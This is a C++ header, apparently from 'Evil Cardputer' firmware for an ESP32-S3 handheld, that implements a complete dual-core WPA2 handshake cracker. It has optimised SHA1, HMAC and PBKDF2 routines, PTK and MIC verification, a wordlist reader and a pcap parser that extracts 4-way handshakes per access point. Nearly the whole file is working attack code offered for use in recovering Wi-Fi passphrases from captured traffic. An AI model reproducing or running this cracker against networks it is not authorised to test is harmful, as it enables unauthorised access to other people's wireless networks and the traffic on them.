#pragma once
// Aircrack dual-core WPA2 engine - faithful port of V1's IRAM SHA1 cracker
// (EvilCardputer-v-1-5-9.ino, grep 38036..38314 + the multi-AP pcap parser at
// 13789). Software SHA1 in IRAM (no mbedtls HW-SHA mutex that serializes the two
// cores), pre-computed HMAC pads + a specialized 20-byte path, a 4KB buffered
// wordlist reader, and a FreeRTOS producer/consumer across both cores. ~13 pw/s
// on an ESP32-S3 vs ~2 pw/s for the mbedtls mono path. Device-agnostic: all SD
// access goes through storage(). One AP is cracked per call; the module layer
// drives multi-AP and [ALL] selection and persistence.
#include <Arduino.h>
#include <string.h>
#include <freertos/FreeRTOS.h>
#include <freertos/task.h>
#include <freertos/queue.h>
#include <freertos/semphr.h>
#include <esp_task_wdt.h>
#include "../../core/storage.h"

namespace evil {
namespace wpa2crack {

// ---- Tuning (V1 parity) ----
static const size_t   EVIL_WPA2_MAX_PCAPREC = 2048;
static const uint32_t CRACK_YIELD_MS        = 1;     // #83 fix: 1ms yield (was 2ms)...
static const uint32_t CRACK_YIELD_EVERY     = 1;     // #83 fix: ...on EVERY try. Yielding only every Nth
                                                     // try (this session shipped N=8) starves the per-core
                                                     // IDLE task longer than the Task-WDT window -> the
                                                     // device reboots mid-crack ("crash maintenant"). The
                                                     // crack tasks max out both cores, so IDLE0/IDLE1 only
                                                     // run inside these vTaskDelay()s; skipping them is what
                                                     // trips the watchdog. Per-try yield is the proven-safe
                                                     // cadence. The cost is nil: one password is 4096x2
                                                     // HMAC-SHA1 = 16384 SHA1 blocks (fixed by WPA2, ~70ms),
                                                     // which dwarfs a 1ms yield -> same ~13 pw/s, no reboot.
static const uint32_t CRACK_UI_INTERVAL_MS  = 1000;  // LCD refresh cadence
static const size_t   CRACK_WORDLIST_BUFSZ  = 4096;  // no PSRAM on Cardputer
static const int      CRACK_QUEUE_DEPTH     = 8;
static const int      EVIL_WPA2_PASS_MAX    = 64;
static const int      MAX_HS_PER_PCAP       = 12;

// Key-Info masks
static const uint16_t KI_INSTALL = 0x0040;
static const uint16_t KI_ACK     = 0x0080;
static const uint16_t KI_MIC     = 0x0100;
static const uint16_t KI_SECURE  = 0x0200;

struct evil_wpa2_hs_t {
  bool     valid;
  char     ssid[33];
  uint8_t  ssid_len;
  uint8_t  ap[6];
  uint8_t  sta[6];
  uint8_t  anonce[32];
  uint8_t  snonce[32];
  uint8_t  mic[16];
  uint8_t  eapol[256];
  uint16_t eapol_len;
  uint8_t  prf_data[6 + 6 + 32 + 32];
};

struct EvilSha1Ctx { uint32_t state[5]; uint32_t count[2]; uint8_t buf[64]; };
struct EvilHmacPre { EvilSha1Ctx inner; EvilSha1Ctx outer; };

struct EvilPwEntry { char pw[EVIL_WPA2_PASS_MAX]; uint8_t len; };
struct EvilCrackShared {
  const evil_wpa2_hs_t* hs;
  QueueHandle_t         queue;
  volatile bool         found;
  char                  found_pw[EVIL_WPA2_PASS_MAX];
  volatile uint32_t     attempts;
  volatile bool         abort;
  SemaphoreHandle_t     done_sem;
};

struct PcapHsEntry {
  uint8_t  bssid[6];
  uint8_t  sta[6];
  char     ssid[33];
  bool     hasM1, hasM2, hasM3, hasM4;
  bool     paired;
  bool     hasPMKID;
  uint64_t replay_m1;
  uint8_t  anonce[32];
};

// ============================================================================
// SOFTWARE SHA1 - IRAM, O3, no FreeRTOS mutex
// ============================================================================
#define EVILSHA1_ROL(x, n) (((x) << (n)) | ((x) >> (32 - (n))))
#define EVILSHA1_BLK(i) \
  (blk[i & 15] = EVILSHA1_ROL(blk[(i+13)&15] ^ blk[(i+8)&15] ^ blk[(i+2)&15] ^ blk[i&15], 1))

#define EVILR0(v,w,x,y,z,i) z+=((w&(x^y))^y)+blk[i]+0x5A827999u+EVILSHA1_ROL(v,5);w=EVILSHA1_ROL(w,30)
#define EVILR1(v,w,x,y,z,i) z+=((w&(x^y))^y)+EVILSHA1_BLK(i)+0x5A827999u+EVILSHA1_ROL(v,5);w=EVILSHA1_ROL(w,30)
#define EVILR2(v,w,x,y,z,i) z+=(w^x^y)+EVILSHA1_BLK(i)+0x6ED9EBA1u+EVILSHA1_ROL(v,5);w=EVILSHA1_ROL(w,30)
#define EVILR3(v,w,x,y,z,i) z+=(((w|x)&y)|(w&x))+EVILSHA1_BLK(i)+0x8F1BBCDCu+EVILSHA1_ROL(v,5);w=EVILSHA1_ROL(w,30)
#define EVILR4(v,w,x,y,z,i) z+=(w^x^y)+EVILSHA1_BLK(i)+0xCA62C1D6u+EVILSHA1_ROL(v,5);w=EVILSHA1_ROL(w,30)

#define EVILSHA1_80_ROUNDS() \
  EVILR0(a,b,c,d,e, 0);EVILR0(e,a,b,c,d, 1);EVILR0(d,e,a,b,c, 2);EVILR0(c,d,e,a,b, 3); \
  EVILR0(b,c,d,e,a, 4);EVILR0(a,b,c,d,e, 5);EVILR0(e,a,b,c,d, 6);EVILR0(d,e,a,b,c, 7); \
  EVILR0(c,d,e,a,b, 8);EVILR0(b,c,d,e,a, 9);EVILR0(a,b,c,d,e,10);EVILR0(e,a,b,c,d,11); \
  EVILR0(d,e,a,b,c,12);EVILR0(c,d,e,a,b,13);EVILR0(b,c,d,e,a,14);EVILR0(a,b,c,d,e,15); \
  EVILR1(e,a,b,c,d,16);EVILR1(d,e,a,b,c,17);EVILR1(c,d,e,a,b,18);EVILR1(b,c,d,e,a,19); \
  EVILR2(a,b,c,d,e,20);EVILR2(e,a,b,c,d,21);EVILR2(d,e,a,b,c,22);EVILR2(c,d,e,a,b,23); \
  EVILR2(b,c,d,e,a,24);EVILR2(a,b,c,d,e,25);EVILR2(e,a,b,c,d,26);EVILR2(d,e,a,b,c,27); \
  EVILR2(c,d,e,a,b,28);EVILR2(b,c,d,e,a,29);EVILR2(a,b,c,d,e,30);EVILR2(e,a,b,c,d,31); \
  EVILR2(d,e,a,b,c,32);EVILR2(c,d,e,a,b,33);EVILR2(b,c,d,e,a,34);EVILR2(a,b,c,d,e,35); \
  EVILR2(e,a,b,c,d,36);EVILR2(d,e,a,b,c,37);EVILR2(c,d,e,a,b,38);EVILR2(b,c,d,e,a,39); \
  EVILR3(a,b,c,d,e,40);EVILR3(e,a,b,c,d,41);EVILR3(d,e,a,b,c,42);EVILR3(c,d,e,a,b,43); \
  EVILR3(b,c,d,e,a,44);EVILR3(a,b,c,d,e,45);EVILR3(e,a,b,c,d,46);EVILR3(d,e,a,b,c,47); \
  EVILR3(c,d,e,a,b,48);EVILR3(b,c,d,e,a,49);EVILR3(a,b,c,d,e,50);EVILR3(e,a,b,c,d,51); \
  EVILR3(d,e,a,b,c,52);EVILR3(c,d,e,a,b,53);EVILR3(b,c,d,e,a,54);EVILR3(a,b,c,d,e,55); \
  EVILR3(e,a,b,c,d,56);EVILR3(d,e,a,b,c,57);EVILR3(c,d,e,a,b,58);EVILR3(b,c,d,e,a,59); \
  EVILR4(a,b,c,d,e,60);EVILR4(e,a,b,c,d,61);EVILR4(d,e,a,b,c,62);EVILR4(c,d,e,a,b,63); \
  EVILR4(b,c,d,e,a,64);EVILR4(a,b,c,d,e,65);EVILR4(e,a,b,c,d,66);EVILR4(d,e,a,b,c,67); \
  EVILR4(c,d,e,a,b,68);EVILR4(b,c,d,e,a,69);EVILR4(a,b,c,d,e,70);EVILR4(e,a,b,c,d,71); \
  EVILR4(d,e,a,b,c,72);EVILR4(c,d,e,a,b,73);EVILR4(b,c,d,e,a,74);EVILR4(a,b,c,d,e,75); \
  EVILR4(e,a,b,c,d,76);EVILR4(d,e,a,b,c,77);EVILR4(c,d,e,a,b,78);EVILR4(b,c,d,e,a,79)

__attribute__((optimize("O3"), hot))
inline void evil_sha1_transform(uint32_t state[5], const uint8_t buf[64]) {
  uint32_t a=state[0], b=state[1], c=state[2], d=state[3], e=state[4];
  uint32_t blk[16], tmp;
  for (int i=0; i<16; i++) { memcpy(&tmp, buf+i*4, 4); blk[i]=__builtin_bswap32(tmp); }
  EVILSHA1_80_ROUNDS();
  state[0]+=a; state[1]+=b; state[2]+=c; state[3]+=d; state[4]+=e;
}

// Specialized: exactly 20 bytes input with SHA1 padding pre-baked (hot path).
__attribute__((optimize("O3"), hot))
inline void evil_sha1_transform_20b(uint32_t state[5], const uint8_t data[20]) {
  uint32_t a=state[0], b=state[1], c=state[2], d=state[3], e=state[4];
  uint32_t blk[16], tmp;
  memcpy(&tmp, data+ 0, 4); blk[0]=__builtin_bswap32(tmp);
  memcpy(&tmp, data+ 4, 4); blk[1]=__builtin_bswap32(tmp);
  memcpy(&tmp, data+ 8, 4); blk[2]=__builtin_bswap32(tmp);
  memcpy(&tmp, data+12, 4); blk[3]=__builtin_bswap32(tmp);
  memcpy(&tmp, data+16, 4); blk[4]=__builtin_bswap32(tmp);
  blk[5]=0x80000000u;
  blk[6]=blk[7]=blk[8]=blk[9]=blk[10]=blk[11]=blk[12]=blk[13]=0;
  blk[14]=0;
  blk[15]=0x000002A0u; // (64+20)*8 = 672 = 0x2A0
  EVILSHA1_80_ROUNDS();
  state[0]+=a; state[1]+=b; state[2]+=c; state[3]+=d; state[4]+=e;
}

// Specialized: 20 bytes as uint32_t words (already big-endian).
__attribute__((optimize("O3"), hot))
inline void evil_sha1_transform_20w(uint32_t state[5], const uint32_t words[5]) {
  uint32_t a=state[0], b=state[1], c=state[2], d=state[3], e=state[4];
  uint32_t blk[16];
  blk[0]=words[0]; blk[1]=words[1]; blk[2]=words[2]; blk[3]=words[3]; blk[4]=words[4];
  blk[5]=0x80000000u;
  blk[6]=blk[7]=blk[8]=blk[9]=blk[10]=blk[11]=blk[12]=blk[13]=0;
  blk[14]=0;
  blk[15]=0x000002A0u;
  EVILSHA1_80_ROUNDS();
  state[0]+=a; state[1]+=b; state[2]+=c; state[3]+=d; state[4]+=e;
}

inline void evil_sha1_extract(const uint32_t state[5], uint8_t digest[20]) {
  for (int i=0; i<5; i++) { uint32_t s=__builtin_bswap32(state[i]); memcpy(digest+i*4, &s, 4); }
}

inline void evil_sha1_init(EvilSha1Ctx &ctx) {
  ctx.state[0]=0x67452301u; ctx.state[1]=0xEFCDAB89u;
  ctx.state[2]=0x98BADCFEu; ctx.state[3]=0x10325476u;
  ctx.state[4]=0xC3D2E1F0u;
  ctx.count[0]=ctx.count[1]=0;
}

inline void evil_sha1_update(EvilSha1Ctx &ctx, const uint8_t *data, size_t len) {
  uint32_t j = (ctx.count[0] >> 3) & 63;
  if ((ctx.count[0] += (uint32_t)(len << 3)) < (uint32_t)(len << 3)) ctx.count[1]++;
  ctx.count[1] += (uint32_t)(len >> 29);
  if (j + len > 63) {
    size_t i = 64 - j;
    memcpy(ctx.buf + j, data, i);
    evil_sha1_transform(ctx.state, ctx.buf);
    for (; i + 63 < len; i += 64) evil_sha1_transform(ctx.state, data + i);
    j = 0;
    memcpy(ctx.buf, data + i, len - i);
  } else {
    memcpy(ctx.buf + j, data, len);
  }
}

inline void evil_sha1_final(EvilSha1Ctx &ctx, uint8_t digest[20]) {
  uint64_t total_bits = ((uint64_t)ctx.count[1] << 32) | ctx.count[0];
  uint32_t j = (ctx.count[0] >> 3) & 63;
  ctx.buf[j++] = 0x80;
  if (j > 56) { memset(ctx.buf+j, 0, 64-j); evil_sha1_transform(ctx.state, ctx.buf); j=0; }
  memset(ctx.buf+j, 0, 56-j);
  for (int i=0; i<8; i++) ctx.buf[56+i] = (uint8_t)(total_bits >> (56 - i*8));
  evil_sha1_transform(ctx.state, ctx.buf);
  evil_sha1_extract(ctx.state, digest);
}

// ---- HMAC-SHA1 with pre-computed inner/outer pads ----
inline void evil_hmac_precompute(const uint8_t *key, size_t klen, EvilHmacPre &out) {
  uint8_t k_ipad[64], k_opad[64];
  memset(k_ipad, 0x36, 64);
  memset(k_opad, 0x5C, 64);
  uint8_t hk[20];
  if (klen > 64) {
    EvilSha1Ctx t; evil_sha1_init(t);
    evil_sha1_update(t, key, klen);
    evil_sha1_final(t, hk);
    key = hk; klen = 20;
  }
  for (size_t i=0; i<klen; i++) { k_ipad[i] ^= key[i]; k_opad[i] ^= key[i]; }
  evil_sha1_init(out.inner); evil_sha1_update(out.inner, k_ipad, 64);
  evil_sha1_init(out.outer); evil_sha1_update(out.outer, k_opad, 64);
}

// HMAC-SHA1 for 20-byte input, word-level (hot PBKDF2 path).
__attribute__((optimize("O3"), hot))
inline void evil_hmac_sha1_20w(const EvilHmacPre &pre, const uint32_t data[5], uint32_t out[5]) {
  uint32_t state[5];
  memcpy(state, pre.inner.state, 20);
  evil_sha1_transform_20w(state, data);
  uint32_t ih[5] = {state[0], state[1], state[2], state[3], state[4]};
  memcpy(state, pre.outer.state, 20);
  evil_sha1_transform_20w(state, ih);
  memcpy(out, state, 20);
}

// Generic HMAC-SHA1 with precomputed pads (first PBKDF2 iteration / MIC).
inline void evil_hmac_sha1_pre(const EvilHmacPre &pre, const uint8_t *data, size_t dlen, uint8_t *out20) {
  uint8_t inner_hash[20];
  EvilSha1Ctx ctx = pre.inner;
  evil_sha1_update(ctx, data, dlen);
  evil_sha1_final(ctx, inner_hash);
  ctx = pre.outer;
  evil_sha1_update(ctx, inner_hash, 20);
  evil_sha1_final(ctx, out20);
}

// ---- PBKDF2-HMAC-SHA1 (4096 iterations, 32 bytes) ----
__attribute__((optimize("O3"), hot))
inline void evil_pbkdf2(const EvilHmacPre &pre, const uint8_t *salt, size_t slen,
                        uint32_t iters, uint8_t out[32]) {
  uint8_t salt_int[40];
  memcpy(salt_int, salt, slen);
  uint8_t U8[20];
  uint32_t U[5], T[5];

  salt_int[slen]=0; salt_int[slen+1]=0; salt_int[slen+2]=0; salt_int[slen+3]=1;
  evil_hmac_sha1_pre(pre, salt_int, slen+4, U8);
  for (int i=0; i<5; i++) { uint32_t t; memcpy(&t, U8+i*4, 4); U[i]=__builtin_bswap32(t); }
  memcpy(T, U, 20);
  for (uint32_t i=1; i<iters; i++) { evil_hmac_sha1_20w(pre, U, U); T[0]^=U[0]; T[1]^=U[1]; T[2]^=U[2]; T[3]^=U[3]; T[4]^=U[4]; }
  evil_sha1_extract(T, out);

  salt_int[slen+3]=2;
  evil_hmac_sha1_pre(pre, salt_int, slen+4, U8);
  for (int i=0; i<5; i++) { uint32_t t; memcpy(&t, U8+i*4, 4); U[i]=__builtin_bswap32(t); }
  memcpy(T, U, 20);
  for (uint32_t i=1; i<iters; i++) { evil_hmac_sha1_20w(pre, U, U); T[0]^=U[0]; T[1]^=U[1]; T[2]^=U[2]; T[3]^=U[3]; T[4]^=U[4]; }
  evil_sha1_extract(T, out+20);
}

// ---- PRF-512 (PTK derivation) + MIC verification ----
inline void evil_prf512(const uint8_t pmk[32], const uint8_t *data, uint8_t ptk[64]) {
  static const char label[] = "Pairwise key expansion";
  uint8_t ctr = 0; size_t pos = 0;
  EvilHmacPre pre; evil_hmac_precompute(pmk, 32, pre);
  while (pos < 64) {
    EvilSha1Ctx ctx = pre.inner;
    evil_sha1_update(ctx, (const uint8_t*)label, sizeof(label));  // label + NUL separator
    evil_sha1_update(ctx, data, 6+6+32+32);
    evil_sha1_update(ctx, &ctr, 1);
    uint8_t inner_hash[20]; evil_sha1_final(ctx, inner_hash);
    EvilSha1Ctx octx = pre.outer;
    evil_sha1_update(octx, inner_hash, 20);
    uint8_t digest[20]; evil_sha1_final(octx, digest);
    size_t c = (64-pos < 20) ? (64-pos) : 20;
    memcpy(ptk+pos, digest, c);
    pos += c; ctr++;
  }
}

inline bool evil_verify_mic(const evil_wpa2_hs_t &hs, const uint8_t ptk[64]) {
  uint8_t mic[20];
  EvilHmacPre pre; evil_hmac_precompute(ptk, 16, pre);
  evil_hmac_sha1_pre(pre, hs.eapol, hs.eapol_len, mic);
  return memcmp(mic, hs.mic, 16) == 0;
}

__attribute__((optimize("O3"), hot))
inline bool evil_try_password(const EvilCrackShared &S, const char *pw, uint8_t pw_len) {
  const evil_wpa2_hs_t &hs = *S.hs;
  EvilHmacPre pw_pre;
  evil_hmac_precompute((const uint8_t*)pw, pw_len, pw_pre);
  uint8_t pmk[40];   // 40 not 32: evil_pbkdf2 writes the 2nd 20-byte block at pmk[20..39]
  evil_pbkdf2(pw_pre, (const uint8_t*)hs.ssid, hs.ssid_len, 4096, pmk);
  uint8_t ptk[64];
  evil_prf512(pmk, hs.prf_data, ptk);
  return evil_verify_mic(hs, ptk);
}

inline void evil_crack_worker(void *arg) {
  EvilCrackShared &S = *(EvilCrackShared*)arg;
  EvilPwEntry entry;
  uint32_t sinceYield = 0;   // #83: yield every CRACK_YIELD_EVERY tries, not every one
  while (true) {
    if (xQueueReceive(S.queue, &entry, portMAX_DELAY) != pdTRUE) break;
    if (entry.len == 0) break;  // poison pill
    if (S.found || S.abort) { __atomic_fetch_add(&S.attempts, 1, __ATOMIC_RELAXED); continue; }
    if (evil_try_password(S, entry.pw, entry.len)) { S.found = true; memcpy(S.found_pw, entry.pw, entry.len + 1); }
    __atomic_fetch_add(&S.attempts, 1, __ATOMIC_RELAXED);
    if (CRACK_YIELD_MS > 0 && ++sinceYield >= CRACK_YIELD_EVERY) { sinceYield = 0; vTaskDelay(pdMS_TO_TICKS(CRACK_YIELD_MS)); }
  }
  xSemaphoreGive(S.done_sem);
  vTaskDelete(NULL);
}

// ---- Buffered wordlist reader (4KB SRAM) ----
struct EvilWordlistReader {
  fs::File* file; uint8_t* buf; size_t cap, len, pos; bool eof;
  bool init(fs::File *f) { file = f; cap = CRACK_WORDLIST_BUFSZ; buf = (uint8_t*)malloc(cap); len = pos = 0; eof = false; return buf != nullptr; }
  void deinit() { if (buf) { free(buf); buf = nullptr; } }
  void refill() {
    if (eof) return;
    size_t rem = len - pos;
    if (rem) memmove(buf, buf + pos, rem);
    len = rem; pos = 0;
    size_t rd = file->read(buf + len, cap - len);
    len += rd;
    if (rd == 0) eof = true;
  }
  bool nextLine(char *out, size_t max_len) {
    while (true) {
      for (size_t i = pos; i < len; i++) {
        if (buf[i] == '\n') {
          size_t ll = i - pos;
          if (ll > 0 && buf[pos + ll - 1] == '\r') ll--;
          size_t cp = (ll < max_len) ? ll : max_len;
          memcpy(out, buf + pos, cp); out[cp] = '\0'; pos = i + 1; return true;
        }
      }
      if (eof) {
        size_t rem = len - pos;
        if (!rem) return false;
        if (buf[pos + rem - 1] == '\r') rem--;
        size_t cp = (rem < max_len) ? rem : max_len;
        memcpy(out, buf + pos, cp); out[cp] = '\0'; pos = len; return cp > 0;
      }
      refill();
    }
  }
};

// ---- pcap helpers ----
inline void macToStr(const uint8_t m[6], char out[18]) {
  snprintf(out, 18, "%02X:%02X:%02X:%02X:%02X:%02X", m[0],m[1],m[2],m[3],m[4],m[5]);
}
inline bool macEq(const uint8_t a[6], const uint8_t b[6]) { return memcmp(a, b, 6) == 0; }
inline uint64_t readBE64(const uint8_t *p) { uint64_t v = 0; for (int i = 0; i < 8; i++) v = (v << 8) | p[i]; return v; }

inline void tryParseBeaconSSID(const uint8_t *frm, uint32_t len, evil_wpa2_hs_t &hs) {
  if (len < 36) return;
  uint16_t fc = (uint16_t)frm[0] | ((uint16_t)frm[1] << 8);
  uint8_t type = (fc & 0x000C) >> 2, sub = (fc & 0x00F0) >> 4;
  if (type != 0x00 || sub != 0x08) return;
  const uint8_t *bssid = frm + 16;
  uint32_t off = 24; if (len < off + 12) return; off += 12;
  while (off + 2 <= len) {
    uint8_t id = frm[off], il = frm[off+1]; off += 2;
    if (off + il > len) break;
    if (id == 0x00) {
      if (il == 0 || il > 32) return;
      if (hs.ssid[0] == '\0') { memcpy(hs.ssid, frm + off, il); hs.ssid[il] = '\0'; memcpy(hs.ap, bssid, 6); }
      return;
    }
    off += il;
  }
}

inline int findSnapEapol(const uint8_t *frm, uint32_t len) {
  if (len < 8) return -1;
  for (uint32_t i = 0; i + 8 <= len; i++)
    if (frm[i]==0xAA && frm[i+1]==0xAA && frm[i+2]==0x03 && frm[i+3]==0x00 &&
        frm[i+4]==0x00 && frm[i+5]==0x00 && frm[i+6]==0x88 && frm[i+7]==0x8E) return (int)i;
  return -1;
}

inline int findOrAddBssid(PcapHsEntry *entries, int &count, const uint8_t bssid[6]) {
  for (int i = 0; i < count; i++) if (memcmp(entries[i].bssid, bssid, 6) == 0) return i;
  if (count >= MAX_HS_PER_PCAP) return -1;
  int idx = count++;
  memset(&entries[idx], 0, sizeof(PcapHsEntry));
  memcpy(entries[idx].bssid, bssid, 6);
  return idx;
}

// Multi-handshake parser: groups EAPOL by BSSID, validates M1+M2 per AP.
inline int parsePcapMultiHS(const String& path, PcapHsEntry *entries, int maxEntries, bool &hasBeacon) {
  (void)maxEntries;
  fs::File f = storage().open(path.c_str(), "r", false);
  if (!f) return 0;
  hasBeacon = false; int count = 0;
  uint8_t ghdr[24];
  if (f.read(ghdr, 24) != 24) { f.close(); return 0; }
  if (!(ghdr[0]==0xD4 && ghdr[1]==0xC3 && ghdr[2]==0xB2 && ghdr[3]==0xA1)) { f.close(); return 0; }
  const size_t MAX_REC = 2048;
  uint8_t *rec = (uint8_t*)malloc(MAX_REC);
  if (!rec) { f.close(); return 0; }

  while (f.available() >= 16) {
    uint8_t rh[16];
    if (f.read(rh, 16) != 16) break;
    uint32_t incl_len = (uint32_t)rh[8] | ((uint32_t)rh[9]<<8) | ((uint32_t)rh[10]<<16) | ((uint32_t)rh[11]<<24);
    if (incl_len == 0 || incl_len > MAX_REC) {
      if (incl_len > 0 && incl_len <= 65535) { f.seek(f.position() + incl_len); continue; }
      break;
    }
    if (f.read(rec, incl_len) != (int)incl_len) break;

    if (incl_len >= 36) {
      uint16_t fc = (uint16_t)rec[0] | ((uint16_t)rec[1] << 8);
      uint8_t ftype = (fc & 0x000C) >> 2, fsub = (fc & 0x00F0) >> 4;
      if (ftype == 0x00 && fsub == 0x08) {
        hasBeacon = true;
        const uint8_t *bssid = rec + 16;
        int idx = findOrAddBssid(entries, count, bssid);
        if (idx >= 0 && entries[idx].ssid[0] == '\0') {
          uint32_t off = 24 + 12;
          while (off + 2 <= incl_len) {
            uint8_t id = rec[off], il = rec[off+1]; off += 2;
            if (off + il > incl_len) break;
            if (id == 0x00 && il > 0 && il <= 32) { memcpy(entries[idx].ssid, rec + off, il); entries[idx].ssid[il] = '\0'; break; }
            off += il;
          }
        }
      }
    }

    int snapOff = findSnapEapol(rec, incl_len);
    if (snapOff < 0) continue;
    const uint8_t *eapol = rec + snapOff + 8;
    uint32_t eapolAvail = incl_len - (snapOff + 8);
    if (eapolAvail < 99) continue;
    if (eapol[1] != 0x03) continue;
    const uint8_t *key = eapol + 4;
    uint16_t ki = ((uint16_t)key[1] << 8) | key[2];
    bool ack = ki & KI_ACK, mic = ki & KI_MIC, install = ki & KI_INSTALL, secure = ki & KI_SECURE;
    const uint8_t *addr1 = rec + 4, *addr2 = rec + 10;
    uint64_t replay = 0; for (int i = 0; i < 8; i++) replay = (replay << 8) | key[5 + i];

    if (ack && !mic) {
      int idx = findOrAddBssid(entries, count, addr2);
      if (idx >= 0) {
        entries[idx].hasM1 = true; entries[idx].replay_m1 = replay;
        memcpy(entries[idx].sta, addr1, 6); memcpy(entries[idx].anonce, key + 13, 32);
        if (!entries[idx].hasPMKID && eapolAvail > 99) {
          uint16_t kdLen = ((uint16_t)key[93] << 8) | key[94];
          if (kdLen >= 20 && (snapOff + 8 + 4 + 95 + kdLen) <= incl_len) {
            const uint8_t *kd = key + 95;
            for (uint32_t k = 0; k + 6 <= kdLen; k++)
              if (kd[k]==0xDD && kd[k+2]==0x00 && kd[k+3]==0x0F && kd[k+4]==0xAC && kd[k+5]==0x04) { entries[idx].hasPMKID = true; break; }
          }
        }
      }
    }
    if (!ack && mic && !install && !secure) {
      int idx = findOrAddBssid(entries, count, addr1);
      if (idx >= 0) {
        entries[idx].hasM2 = true;
        if (entries[idx].hasM1 && replay == entries[idx].replay_m1 && memcmp(addr2, entries[idx].sta, 6) == 0) entries[idx].paired = true;
      }
    }
    if (ack && mic && install && secure) { int idx = findOrAddBssid(entries, count, addr2); if (idx >= 0) entries[idx].hasM3 = true; }
    if (!ack && mic && !install && secure) { int idx = findOrAddBssid(entries, count, addr1); if (idx >= 0) entries[idx].hasM4 = true; }
  }
  free(rec); f.close();
  return count;
}

// Re-read a pcap and build the full handshake for one target BSSID.
inline bool evil_wpa2_extract_by_bssid(const String &path, const uint8_t targetBssid[6],
                                       const char *ssid, evil_wpa2_hs_t &hs) {
  memset(&hs, 0, sizeof(hs));
  fs::File f = storage().open(path.c_str(), "r", false);
  if (!f) return false;
  uint8_t gh[24];
  if (f.read(gh, 24) != 24) { f.close(); return false; }
  if (!(gh[0]==0xD4 && gh[1]==0xC3 && gh[2]==0xB2 && gh[3]==0xA1)) { f.close(); return false; }
  bool gotM1 = false, gotM2 = false; uint64_t replay_m1 = 0;
  // #83 fix: a 2KB record buffer on the loopTask's 8KB stack (on top of run()'s
  // PcapHsEntry[12] + the hs struct) overflowed the stack canary = "crash toujours
  // au lancement" the moment a pcap was selected. parsePcapMultiHS already heap-allocs
  // its copy; do the same here instead of putting it on the stack.
  uint8_t* rec = (uint8_t*)malloc(EVIL_WPA2_MAX_PCAPREC);
  if (!rec) { f.close(); return false; }
  while (f.available() > 16) {
    uint8_t rh[16];
    if (f.read(rh, 16) != 16) break;
    uint32_t incl = (uint32_t)rh[8] | ((uint32_t)rh[9]<<8) | ((uint32_t)rh[10]<<16) | ((uint32_t)rh[11]<<24);
    if (!incl || incl > EVIL_WPA2_MAX_PCAPREC) { f.seek(f.position() + incl); continue; }
    if (f.read(rec, incl) != (int)incl) break;
    if (!ssid || ssid[0] == '\0') tryParseBeaconSSID(rec, incl, hs);
    int snap = findSnapEapol(rec, incl);
    if (snap < 0) continue;
    const uint8_t *addr1 = rec + 4, *addr2 = rec + 10, *eapol = rec + snap + 8;
    // Match parsePcapMultiHS: findSnapEapol only guarantees snap in [0, incl-8], so
    // require the full fixed key header (incl. the M1 anonce at key+13..44) to be in
    // the record before dereferencing eapol[1]/[2]/[3], key[1]/[2], readBE64(key+5)
    // and memcpy(key+13,32). Prevents a heap over-read on a crafted/truncated pcap.
    uint32_t eapolAvail = incl - (snap + 8);
    if (eapolAvail < 99) continue;
    if (eapol[1] != 0x03) continue;
    uint16_t eap_len = (eapol[2]<<8)|eapol[3];
    uint16_t total = 4 + eap_len;
    if (snap + 8 + total > incl) continue;
    const uint8_t *key = eapol + 4;
    uint16_t ki = (key[1]<<8)|key[2];
    bool ack = ki & KI_ACK, mic = ki & KI_MIC, inst = ki & 0x0040, sec = ki & 0x0200;
    uint8_t keyver = ki & 7; uint64_t replay = readBE64(key + 5);
    if (!gotM1 && ack && !mic && memcmp(addr2, targetBssid, 6) == 0) {
      memcpy(hs.anonce, key + 13, 32); memcpy(hs.ap, addr2, 6); memcpy(hs.sta, addr1, 6);
      replay_m1 = replay; gotM1 = true; continue;
    }
    if (!gotM2 && !ack && mic && !inst && !sec && (keyver >= 1 && keyver <= 3) && memcmp(addr1, targetBssid, 6) == 0) {
      if (!gotM1) continue;
      if (replay != replay_m1) continue;
      if (!macEq(addr2, hs.sta) || !macEq(addr1, hs.ap)) continue;
      // A real M2 EAPOL is ~121 B; `total` comes from the attacker/file 802.1X length field (up to
      // ~2040). Reject anything too small for the MIC read or larger than hs.eapol[] -> no overflow
      // from a crafted .pcap.
      if (total < 97 || total > (int)sizeof(hs.eapol)) continue;
      memcpy(hs.snonce, key + 13, 32); memcpy(hs.mic, eapol + 81, 16);
      memcpy(hs.eapol, eapol, total); memset(hs.eapol + 81, 0, 16);
      hs.eapol_len = total; gotM2 = true; continue;
    }
  }
  f.close();
  free(rec);   // #83: done reading; prf_data below uses only hs fields
  if (ssid && ssid[0] && !hs.ssid[0]) { strncpy(hs.ssid, ssid, 32); hs.ssid[32] = '\0'; }
  if (!(gotM1 && gotM2 && hs.ssid[0])) return false;
  uint8_t *p = hs.prf_data;
  if (memcmp(hs.ap, hs.sta, 6) < 0) { memcpy(p, hs.ap, 6); p+=6; memcpy(p, hs.sta, 6); p+=6; }
  else { memcpy(p, hs.sta, 6); p+=6; memcpy(p, hs.ap, 6); p+=6; }
  if (memcmp(hs.anonce, hs.snonce, 32) < 0) { memcpy(p, hs.anonce, 32); p+=32; memcpy(p, hs.snonce, 32); }
  else { memcpy(p, hs.snonce, 32); p+=32; memcpy(p, hs.anonce, 32); }
  hs.ssid_len = strlen(hs.ssid); hs.valid = true;
  return true;
}

#undef EVILSHA1_ROL
#undef EVILSHA1_BLK
#undef EVILR0
#undef EVILR1
#undef EVILR2
#undef EVILR3
#undef EVILR4
#undef EVILSHA1_80_ROUNDS

}  // namespace wpa2crack
}  // namespace evil
